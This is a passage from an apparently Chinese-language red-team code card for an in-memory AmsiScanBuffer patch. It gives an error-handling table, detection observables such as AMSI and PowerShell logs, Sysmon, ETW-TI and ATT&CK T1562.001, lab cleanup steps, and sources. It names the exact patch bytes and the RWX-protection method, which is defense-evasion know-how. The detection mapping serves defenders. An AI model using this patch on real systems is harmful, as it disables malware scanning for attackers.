| 入口已是补丁字节 | 记 WARN `patch.already_patched`，不写内存、不覆盖已有备份 | 0 | `E_OK`（幂等） |
| `--restore` 成功 | 优先读 `--backup` 的 `orig_hex`，缺失时从磁盘 System32 `amsi.dll` 的 PE 导出表重算；仅当入口为已知补丁字节（或显式提供了备份）才写回并校验 | 0 | `E_OK`（`backup.read`/`restore.applied`） |
| `--restore` 入口已是原字节 | 不写内存，记 `restore.not_needed` | 0 | `E_OK` |
| `--restore` 遇到未知字节且无备份 | 内存入口既非原字节也非已知补丁，拒绝写回，避免冲掉其它产品钩子 | 3 | `E_VERIFY`（`restore.unknown_bytes`） |
| 非 x64 构建 | 编译期/运行期位数检查拒绝；x86 需 8 字节 `ret 0x18` 桩，不在本卡范围 | 3 | `E_VERIFY`（`fatal`） |
| `LoadLibraryW`/`GetProcAddress` 失败 | 记错误码，不调用 `VirtualProtect` | 2 | `E_INTERNAL`（`fatal`） |
| 加载到的 `amsi.dll` 不在 System32 | 记 `module.reject` 并 `FreeLibrary`，不改内存（防 DLL 搜索顺序劫持） | 3 | `E_VERIFY` |
| `VirtualQuery` 非 `MEM_IMAGE`、区域不足 6 字节或 `PAGE_NOACCESS` | 拒绝写入 | 3 | `E_VERIFY`（`fatal`） |
| 磁盘 PE 导出表解析失败 | 记 WARN `disk.orig`；已有内存原字节仍可写备份并继续补丁，`--restore` 无备份时则缺恢复源退出 3 | 0（补丁）或 3（恢复） | `E_VERIFY` |
| 备份文件写入失败：`ERROR_ACCESS_DENIED` | 在改内存之前退出，不触碰 `amsi.dll` | 4 | `E_PERM`（`fatal`） |
| 备份文件写入失败：其他 I/O 错误 | 同上，错误码写入 `err` | 2 | `E_INTERNAL`（`fatal`） |
| `VirtualProtect` 改 RWX 返回 `ERROR_ACCESS_DENIED` | 未写字节，记 `patch.protect` 后退出（CFG/CIG/ACG 或 EDR 保护页面的预期失败面，未实测） | 4 | `E_PERM` |
| `VirtualProtect` 改 RWX 返回其他错误 | 未写字节，退出 2 | 2 | `E_INTERNAL` |
| `FlushInstructionCache` 或恢复保护失败 | 析构守卫按基线保护恢复页保护；`modified` 分支用原字节回滚，回滚成功返回原错误码，回滚失败返回回滚错误码 | 2 | `E_INTERNAL` |
| 写入后回读字节不符、探针返回值或 `*result` 不符 | 抛 `PatchError`，`catch` 用原字节回滚到基线保护，返回 3；回滚失败返回回滚错误码 | 3（或回滚错误码） | `E_VERIFY`（`patch.rollback`） |
| 显式 `--config` 或 `CSKF_CONFIG` 不存在 | 不继续合并，退出 1 | 1 | `E_ARG` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| JSON 字段类型不符、备份文件缺 `orig_hex` 或格式非法 | 校验失败 | 3 | `E_VERIFY` |
| `--log-level` 或 JSON `log_level` 非枚举、`--backup` 路径为空/非法 UTF-8/超 260 字符 | 参数校验失败 | 1 | `E_ARG` |
| 低于 `<LOG_LEVEL>` 的事件 | 不写 `stderr`，成功流程仍退出 0 | — | — |

## 对应检测观测

以下观测点按库内 [AMSI 检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)、[机制与源码拆解](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 与 [遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md) 整理；本卡只做文档核对，未在实机采集事件，具体事件号与字段名以目标 Windows/PowerShell 版本的 manifest 为准，规则命中与误报阈值**写卡时回填**。

- **AMSI operational 日志缺失/异常**：部分终端监控采集 `Microsoft-Windows-AMSI/Operational` 的 AMSI 扫描与提供程序活动；本补丁使扫描入口直接返回 `E_INVALIDARG`，预期表现为「已知会触发脚本块扫描的动作之后，AMSI operational 日志缺失或出现连续失败/空档」。该通道在不同 Windows 版本上的默认启用状态与字段名需按本机 manifest 核对，未入库的规则名**写卡时回填**。相邻的强信号是 `Microsoft-Windows-PowerShell/Analytic` 的 `PSEventId.Amsi_Init` 事件（`PSTask.Amsi`，字段 `state`、`context`）：`state` 出现 `AmsiScanBuffer-0x80070057`（十进制 `-2147024809`）且与同一 `context` 先前的 `init-False` 相邻，即「初始化成功后反复扫描失败」，区别于 `init-True`/`ScanContent-InitFail` 的初始化失败类降级；Analytic 通道默认不落盘，需显式开启。Defender 侧可对照 `Microsoft-Windows-Windows Defender/Operational` 事件 1116/1117 是否缺少对应 AMSI 检出（字段取值依赖 Defender 版本，写卡时回填）。
- **`AmsiScanBuffer` / `amsi.dll` 内存页改动**：按 PE 导出表定位 `AmsiScanBuffer` RVA 后比对入口前 6 字节是否为 `B8 57 00 07 80 C3`，并把 `amsi.dll` 的 `.text` 与磁盘 `C:\Windows\System32\amsi.dll` 逐节比对；**不要固定 RVA 或全文件搜字节**，以免跨版本失效或误报其它返回 `E_INVALIDARG` 的函数。`VirtualProtect` 把 `MEM_IMAGE` 页从 `PAGE_EXECUTE_READ`（`0x20`）临时改为 `PAGE_EXECUTE_READWRITE`（`0x40`）再恢复，具备用户态钩子或内核回调/ETW-TI 消费能力的 EDR 可看到 `VirtualProtect`/`NtProtectVirtualMemory` 与写入；轮询页保护易错过 RWX 窗口。同进程补丁不产生 Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `PROCESS_VM_WRITE` 0x20/`PROCESS_VM_OPERATION` 0x8），不能把「没有 Sysmon 10」判为无补丁；本程序 `LoadLibraryW` 可能触发 Sysmon 7（`ImageLoad`，`ImageLoaded` 为 `\System32\amsi.dll`），若加载路径不在 System32 则程序主动拒绝。对应的 YARA/Sigma 规则名与阈值**写卡时回填**。
- **PowerShell 4104 脚本块日志对照**：`Microsoft-Windows-PowerShell/Operational` 事件 4104 字段 `ScriptBlockId`、`Path`、`ScriptBlockText`（以 manifest 为准），开启 ScriptBlockLogging 时产生；补丁不阻止 4104，因此「4104 有脚本块文本，而同一时间窗 AMSI 状态事件为 `AmsiScanBuffer-0x80070057` 或 Defender 1116 缺失」是扫描降级的关键对照。4104 文本中 `AmsiScanBuffer`、`GetProcAddress`、`VirtualProtect`、`0x80070057` 共现只作加权线索，合法安全工具也会使用。库内方向见 [无文件执行与脚本引擎：检测映射](../../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md) 第 2.1 节。
- **ETW-TI 与 EDR 内存扫描**：`Microsoft-Windows-Threat-Intelligence`（ETW-TI）由内核发射，可观察跨进程内存分配/写入/保护修改等事件；本卡是同进程改保护与写字节，是否产生对应 TI 事件、具体 Task/Keyword 与字段需按目标 EDR 消费者与系统版本核对（库内 [遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md) 记录 ETW-TI 需 ELAM + PPL/Antimalware-Light 准入，普通 Sysmon/ETW 会话收不到）。具备内存扫描的 EDR 可对比映像页与磁盘文件、命中入口补丁字节；HVCI（内存完整性）主要保护内核代码，用户态 `amsi.dll` 补丁不受其约束，不能当作缓解。Sysmon 事件字段与配置见 [Sysmon 日志采集 README](../../../../Sysmon日志采集/README.md)。
- **ATT&CK 回填**：`T1562.001`（Impair Defenses: Disable or Modify Tools，[官方页](https://attack.mitre.org/techniques/T1562/001/)；Windows，战术 Defense Evasion/TA0005），对应「削弱或禁用 AMSI 扫描接口」这一类防御削弱；库内该补丁专属检测规则映射条目**写卡时回填**。

## 清理与回滚

- 程序内回滚：补丁模式写入后若回读校验或 `--probe` 失败，或发生受控/未预期异常，`catch` 分支用保存的原 6 字节再次调用 `apply_bytes` 恢复入口并按 `VirtualQuery` 基线恢复页保护，记 `patch.rollback`；备份文件写入失败时尚未改内存。
- `--restore` 手工恢复：`AmsiScanBuffer补丁.exe --restore --backup ./amsi_scanbuffer_backup.txt` 读备份中的 `orig_hex` 写回原字节并恢复基线保护；备份丢失时删去 `--backup` 让程序从磁盘 System32 `amsi.dll` 的 PE 导出表重算原字节（仅当内存入口是已知补丁字节时允许写回）。恢复后复验：用内存扫描或导出表对比工具确认 `AmsiScanBuffer` 入口 6 字节与磁盘 `amsi.dll` 一致、`VirtualQuery` 的 `Protect` 回到 `PAGE_EXECUTE_READ`（`0x20`）。
- 进程与虚拟机：补丁只作用于当时运行的自有靶场进程；结束该自建测试进程（例如 `Stop-Process -Id <TARGET_PID> -Force`，仅对已确认的自建 PID 操作），或关闭隔离测试虚拟机并恢复测试前快照；新进程加载的是干净的 `amsi.dll`。若回滚失败导致页面处于不可预期状态，优先重启自建测试进程/恢复快照，不手工改写系统 DLL 文件。
- 删除测试产物：删除编译产生的 `AmsiScanBuffer补丁.exe`、`.obj`，备份文件 `amsi_scanbuffer_backup.txt`、重定向的 `stderr` 日志与临时 `cskf.json`；核对仓库中只保留本卡 Markdown，无二进制、日志和备份残留在提交范围。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL`）；若为采集临时启用 PowerShell Analytic 通道或调整 Sysmon 配置，用备份配置恢复，并删除采集到的 evtx 副本；复验 `Get-ChildItem Env:CSKF_*` 为空、事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../../RED-C2X-HANDOFF.md)：R-C2X-29 需求行与交付约定。
- [免杀与终端规避代码卡 README](../../README.md)：`规避/AMSI/` 子目录用途、依赖顺序与 R-C2X-29 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [AMSI 架构与绕过：机制与源码拆解](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md)、[AmsiScanBuffer 补丁实现对照注释](../../../../终端检测机制深挖/AMSI架构与绕过/拆解注释/AmsiScanBuffer补丁实现对照注释.md)、[检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)：`AmsiScanBuffer` 签名、补丁字节、调用约定、PowerShell 失败放行、检测面与盲区。
- [AmsiBypass.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/AmsiScanBufferBypass/AmsiBypass.cs)（`rasta-mouse/AmsiScanBufferBypass`，commit `90ac15b72430a9d3920a1e535aa216da7c8f147c`，GPL-3.0-only）、[Amsi.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/SharpSploit/Amsi.cs)（`cobbr/SharpSploit`，commit `c16931ddb8cd2335e0bd26feb9aaa35f449d48db`，BSD-3-Clause）：本卡只做对照与相对链接引用，不复制其源码、不合并再分发；上游许可全文见 [上游原文/README.md](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/README.md)。
- [nf-amsi-amsiscanbuffer.md](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiscanbuffer.md)、[SecuritySupport.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/PowerShell/src/System.Management.Automation/security/SecuritySupport.cs)、[CompiledScriptBlock.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/PowerShell/src/System.Management.Automation/engine/runtime/CompiledScriptBlock.cs)、[security-features.md](../../../../内存与执行环境/无文件执行与脚本引擎/上游原文/MicrosoftDocs-PowerShell-Docs/reference/docs-conceptual/security/security-features.md)：API 契约、PowerShell 7.x 扫描与失败分支、5.1/7.x 差异、CLM 与 4104 日志。
- [无文件执行与脚本引擎：检测映射](../../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md)、[遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)、[Sysmon 日志采集 README](../../../../Sysmon日志采集/README.md)：4104 字段、ETW-TI 准入、Sysmon 事件边界。

### 官方文档与上游出处（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| AmsiScanBuffer function (amsi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiscanbuffer> | 库内归档 commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`，文档 `ms.date 12/05/2018` | 文档 CC BY 4.0，代码 MIT |
| How AMSI helps / Antimalware Scan Interface Portal | Microsoft（MicrosoftDocs/win32） | <https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal> | 库内归档 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583` | CC BY 4.0 |
| PowerShell Security Features（AMSI Support、ConstrainedLanguage） | Microsoft（PowerShell/Docs） | <https://learn.microsoft.com/en-us/powershell/scripting/security/security-features> | 库内归档对应 PowerShell 文档分支（5.1 与 7.x 章节并存） | CC BY 4.0 |
| VirtualProtect / FlushInstructionCache / LoadLibraryW / GetProcAddress | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> ；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibraryw> ；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress> | Windows SDK 10.0.22621 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| AmsiScanBufferBypass（AmsiBypass.cs） | RastaMouse（Daniel Duggan） | <https://github.com/rasta-mouse/AmsiScanBufferBypass> | commit `90ac15b72430a9d3920a1e535aa216da7c8f147c` | GPL-3.0-only（仅链接引用，不复制代码） |
| SharpSploit（Amsi.cs） | Ryan Cobb（@cobbr_io） | <https://github.com/cobbr/SharpSploit> | commit `c16931ddb8cd2335e0bd26feb9aaa35f449d48db` | BSD-3-Clause（仅链接引用，不复制代码） |
| MITRE ATT&CK：T1562.001 Impair Defenses: Disable or Modify Tools | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562/001/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；上游 GPL-3.0-only 与 BSD-3-Clause 源码仅以库内相对链接引用，不并入本卡源码、不构成再授权。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意代码，示例地址、RVA、日志时间戳均为虚构。

取得日期：2026-12-22。
